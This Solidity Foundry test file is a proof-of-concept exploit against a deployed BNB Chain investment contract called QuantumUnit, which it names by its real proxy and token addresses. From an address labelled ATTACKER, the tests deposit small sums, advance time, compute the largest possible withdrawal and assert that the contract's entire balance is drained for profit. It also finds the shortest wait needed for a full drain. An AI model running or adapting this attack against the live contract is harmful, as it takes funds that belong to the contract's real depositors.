// SPDX-License-Identifier: MIT
pragma solidity ^0.8.25;
import "forge-std/Test.sol";

interface IQuantumUnit {
    function owner() external view returns (address);
    function tokenAddress() external view returns (address);
    function protocolFeePercent() external view returns (uint256);
    function refererFeePercent() external view returns (uint256);
    function withdrawFee() external view returns (uint256);
    function minInvestSum() external view returns (uint256);
    function minWithdrawSum() external view returns (uint256);
    function tokenReward() external view returns (uint256);
    function interestPerBlock() external view returns (uint256);
    function blockEverySecond() external view returns (uint256);
    function totalReferralPaided() external view returns (uint256);
    function totalWithdrawn() external view returns (uint256);
    function totalUsers() external view returns (uint256);
    function totalInvested() external view returns (uint256);
    function invest(address referer) external payable;
    function withdraw(uint256 sum) external;
    function getBalance(address adr) external view returns (uint256);
    function compounding(uint256 principal, uint256 ratio, uint256 n) external pure returns (uint256);
}
interface IERC20Q {
    function totalSupply() external view returns (uint256);
    function balanceOf(address) external view returns (uint256);
}
interface IUniPair {
    function token0() external view returns (address);
    function token1() external view returns (address);
    function getReserves() external view returns (uint112, uint112, uint32);
}

contract FreshQuantumTest is Test {
    uint256 constant FRESH_PIN = 141276394;
    address constant PROXY = 0x81889aeC6fDC400EC9786516c3adC14D59fc361E;
    address constant IMPL = 0x958c860C0195C0f66FBE46e3Bad2F416964C25e8;
    address constant QTOKEN = 0x7641a5ea7dFaFe7462936dFA880E456F7E3b5f4d;
    address constant QIMPL = 0x5d00d813e452f6De6614Ef77E6f5A60013a5D2AE;
    address constant OWNER = 0xf5B00836617791C8426818FED7021239694Aa177;
    address constant QU_USDT_PAIR = 0xC84Ec4b65b7BF2994592D7D3e13D18BEb5CA9e0F;
    address constant USDT = 0x55d398326f99059fF775485246999027B3197955;
    address constant ATTACKER = address(0xA11CE);
    IQuantumUnit qu = IQuantumUnit(PROXY);
    IERC20Q qtoken = IERC20Q(QTOKEN);

    function setUp() public {
        vm.createSelectFork(vm.envOr("BSC_FORK_URL", string("https://bsc-rpc.publicnode.com")), FRESH_PIN);
        vm.deal(ATTACKER, 10 ether);
        require(block.chainid == 56, "bsc");
    }

    function _maxWithdrawSum(uint256 accounting, uint256 contractBal, uint256 fee) internal pure returns (uint256) {
        uint256 hi = accounting;
        uint256 lo = 0;
        for (uint256 i = 0; i < 100; i++) {
            uint256 mid = (lo + hi + 1) / 2;
            uint256 payout = mid - (mid * fee / 1e18);
            if (payout <= contractBal) lo = mid; else hi = mid - 1;
        }
        return lo;
    }

    function test_fresh_state() public {
        emit log_named_uint("fresh_timestamp", block.timestamp);
        emit log_named_uint("proxy_balance_wei", PROXY.balance);
        emit log_named_uint("totalInvested", qu.totalInvested());
        emit log_named_uint("totalWithdrawn", qu.totalWithdrawn());
        emit log_named_uint("totalUsers", qu.totalUsers());
        emit log_named_uint("qu_totalSupply", qtoken.totalSupply());
        emit log_named_uint("qu_owner_balance", qtoken.balanceOf(OWNER));
        emit log_named_uint("qu_pair_balance", qtoken.balanceOf(QU_USDT_PAIR));
        (uint112 r0, uint112 r1, uint32 ts) = IUniPair(QU_USDT_PAIR).getReserves();
        emit log_named_uint("pair_usdt_reserve", uint256(r0));
        emit log_named_uint("pair_qu_reserve", uint256(r1));
        emit log_named_uint("pair_last_swap_ts", uint256(ts));
        assertEq(PROXY.balance, 49045194336038784);
        assertEq(qu.owner(), OWNER);
        assertEq(qu.tokenAddress(), QTOKEN);
        assertEq(qu.protocolFeePercent(), 5e16);
        assertEq(qu.refererFeePercent(), 5e16);
        assertEq(qu.withdrawFee(), 1e17);
        assertEq(qu.minInvestSum(), 1e16);
        assertEq(qu.minWithdrawSum(), 5e15);
        assertEq(qu.tokenReward(), 5e16);
        assertEq(qu.interestPerBlock(), 347222222200);
        assertEq(qu.blockEverySecond(), 3);
        assertEq(qu.totalInvested(), 3241808032773376320);
        assertEq(qu.totalWithdrawn(), 3187313372399999895);
        assertEq(qu.totalReferralPaided(), 162090401638668815);
        assertEq(qu.totalUsers(), 5);
        assertEq(qtoken.totalSupply(), 10159365668619999994);
        assertEq(qtoken.balanceOf(OWNER), 7075899585939999999);
        assertEq(qtoken.balanceOf(QU_USDT_PAIR), 3e18);
        assertEq(uint256(r0), 96e18);
        assertEq(uint256(r1), 3e18);
        assertEq(IUniPair(QU_USDT_PAIR).token0(), USDT);
        assertEq(IUniPair(QU_USDT_PAIR).token1(), QTOKEN);
        assertEq(address(qu).code.length, 1101);
        assertEq(IMPL.code.length, 13207);
        assertEq(QTOKEN.code.length, 1101);
        assertEq(QIMPL.code.length, 13891);
        assertEq(OWNER.code.length, 0);
        bytes32 implSlot = 0x360894a13ba1a3210667c828492db98dca3e2076cc3735a920a3ca505d382bbc;
        assertEq(address(uint160(uint256(vm.load(PROXY, implSlot)))), IMPL);
    }

    function test_immediate_roundtrip_loss_negative_control() public {
        uint256 start = ATTACKER.balance;
        uint256 D = 0.01 ether;
        vm.prank(ATTACKER);
        qu.invest{value: D}(ATTACKER);
        uint256 acc = qu.getBalance(ATTACKER);
        assertEq(acc, D, "same-tx accounting must equal deposit");
        vm.prank(ATTACKER);
        qu.withdraw(acc);
        uint256 loss = start - ATTACKER.balance;
        emit log_named_uint("immediate_accounting", acc);
        emit log_named_uint("immediate_loss_wei", loss);
        emit log_named_uint("immediate_loss_pct_bps_of_deposit", loss * 10000 / D);
        assertEq(loss, D * 5 / 100, "immediate loss = 5% of deposit");
        // atomic flashloan cannot repay: same-block payout 0.9D + 0.05D = 0.95D < D
        uint256 repayable = D * 9 / 10 + D * 5 / 100;
        emit log_named_uint("same_tx_max_repayable_wei", repayable);
        emit log_named_uint("same_tx_shortfall_wei", D - repayable);
        assertLt(repayable, D);
    }

    function test_200day_drain_min_deposit() public {
        uint256 start = ATTACKER.balance;
        uint256 D = 0.01 ether;
        vm.prank(ATTACKER);
        qu.invest{value: D}(ATTACKER);
        emit log_named_uint("contract_after_deposit", PROXY.balance);
        vm.warp(block.timestamp + 200 days);
        uint256 acc = qu.getBalance(ATTACKER);
        uint256 contractBal = PROXY.balance;
        uint256 sum = _maxWithdrawSum(acc, contractBal, qu.withdrawFee());
        uint256 payout = sum - (sum * qu.withdrawFee() / 1e18);
        vm.prank(ATTACKER);
        qu.withdraw(sum);
        uint256 profit = ATTACKER.balance - start;
        uint256 minted = qtoken.balanceOf(ATTACKER);
        emit log_named_uint("accounting_after_200d", acc);
        emit log_named_uint("withdraw_sum", sum);
        emit log_named_uint("withdraw_payout", payout);
        emit log_named_uint("profit_wei", profit);
        emit log_named_uint("contract_left_wei", PROXY.balance);
        emit log_named_uint("qu_minted", minted);
        assertEq(payout, contractBal);
        assertEq(profit, 48545194336038784);
        assertLe(PROXY.balance, 1);
        assertEq(minted, sum * 5 / 100);
        assertEq(minted, 3224733018668821);
    }

    function test_60day_0p1_bnb_variant() public {
        uint256 start = ATTACKER.balance;
        uint256 D = 0.1 ether;
        vm.prank(ATTACKER);
        qu.invest{value: D}(ATTACKER);
        vm.warp(block.timestamp + 60 days);
        uint256 acc = qu.getBalance(ATTACKER);
        uint256 contractBal = PROXY.balance;
        uint256 sum = _maxWithdrawSum(acc, contractBal, qu.withdrawFee());
        vm.prank(ATTACKER);
        qu.withdraw(sum);
        uint256 profit = ATTACKER.balance - start;
        emit log_named_uint("accounting_after_60d", acc);
        emit log_named_uint("withdraw_sum", sum);
        emit log_named_uint("profit_wei", profit);
        emit log_named_uint("contract_left_wei", PROXY.balance);
        assertEq(profit, 44045194336038784);
        assertLe(PROXY.balance, 1);
    }

    function test_31day_0p15_bnb_fast_drain() public {
        uint256 start = ATTACKER.balance;
        uint256 D = 0.15 ether;
        vm.prank(ATTACKER);
        qu.invest{value: D}(ATTACKER);
        vm.warp(block.timestamp + 31 days);
        uint256 acc = qu.getBalance(ATTACKER);
        uint256 contractBal = PROXY.balance;
        uint256 sum = _maxWithdrawSum(acc, contractBal, qu.withdrawFee());
        uint256 payout = sum - (sum * qu.withdrawFee() / 1e18);
        vm.prank(ATTACKER);
        qu.withdraw(sum);
        uint256 profit = ATTACKER.balance - start;
        emit log_named_uint("accounting_after_31d", acc);
        emit log_named_uint("withdraw_sum", sum);
        emit log_named_uint("profit_wei", profit);
        emit log_named_uint("contract_left_wei", PROXY.balance);
        emit log_named_uint("payout", payout);
        assertEq(payout, contractBal);
        assertEq(profit, 41545194336038784);
        assertLe(PROXY.balance, 1);
    }

    function test_30day_min_deposit_partial() public {
        uint256 start = ATTACKER.balance;
        uint256 D = 0.01 ether;
        vm.prank(ATTACKER);
        qu.invest{value: D}(ATTACKER);
        vm.warp(block.timestamp + 30 days);
        uint256 acc = qu.getBalance(ATTACKER);
        uint256 contractBal = PROXY.balance;
        uint256 sum = _maxWithdrawSum(acc, contractBal, qu.withdrawFee());
        vm.prank(ATTACKER);
        qu.withdraw(sum);
        uint256 profit = ATTACKER.balance - start;
        emit log_named_uint("accounting_after_30d", acc);
        emit log_named_uint("withdraw_sum", sum);
        emit log_named_uint("profit_wei", profit);
        emit log_named_uint("contract_left_wei", PROXY.balance);
        assertGt(profit, 0);
    }

    function test_exact_min_periods_full_drain_min_deposit() public {
        uint256 initial = ATTACKER.balance;
        uint256 D = 0.01 ether;
        vm.prank(ATTACKER);
        qu.invest{value: D}(ATTACKER);
        uint256 t0 = block.timestamp;
        uint256 contractBal = PROXY.balance;
        uint256 requiredAcc = (contractBal * 1e18 + 9e17 - 1) / 9e17; // approx ceil(contractBal/0.9)
        // binary search min periods n where maxWithdrawSum(compounding(D,ratio,n), contractBal, fee) payout == contractBal
        uint256 lo = 0; uint256 hi = 8_000_000;
        while (lo < hi) {
            uint256 mid = (lo + hi) / 2;
            uint256 acc = qu.compounding(D, qu.interestPerBlock(), mid);
            uint256 sum = _maxWithdrawSum(acc, contractBal, qu.withdrawFee());
            uint256 payout = sum - (sum * qu.withdrawFee() / 1e18);
            if (payout >= contractBal) hi = mid; else lo = mid + 1;
        }
        uint256 n = lo;
        uint256 accAt = qu.compounding(D, qu.interestPerBlock(), n);
        uint256 accPrev = qu.compounding(D, qu.interestPerBlock(), n - 1);
        uint256 sum = _maxWithdrawSum(accAt, contractBal, qu.withdrawFee());
        uint256 payout = sum - (sum * qu.withdrawFee() / 1e18);
        emit log_named_uint("required_acc_approx", requiredAcc);
        emit log_named_uint("min_periods", n);
        emit log_named_uint("min_seconds", n * 3);
        emit log_named_uint("min_days_x10000", n * 3 * 10000 / 86400);
        emit log_named_uint("start_timestamp", t0);
        emit log_named_uint("maturity_timestamp", t0 + n * 3);
        emit log_named_uint("acc_at_min_periods", accAt);
        emit log_named_uint("acc_at_prev_period", accPrev);
        emit log_named_uint("withdraw_sum_at_min", sum);
        emit log_named_uint("payout_at_min", payout);
        assertEq(payout, contractBal, "full drain at min periods");
        // verify previous period cannot drain
        uint256 sumPrev = _maxWithdrawSum(accPrev, contractBal, qu.withdrawFee());
        uint256 payoutPrev = sumPrev - (sumPrev * qu.withdrawFee() / 1e18);
        assertLt(payoutPrev, contractBal, "previous period should not full drain");
        vm.warp(t0 + n * 3);
        vm.prank(ATTACKER);
        qu.withdraw(sum);
        uint256 totalProfit = ATTACKER.balance - initial;
        emit log_named_uint("profit_at_min_periods", totalProfit);
        assertEq(totalProfit, 48545194336038784);
        assertEq(ATTACKER.balance - initial, 48545194336038784);
    }
}
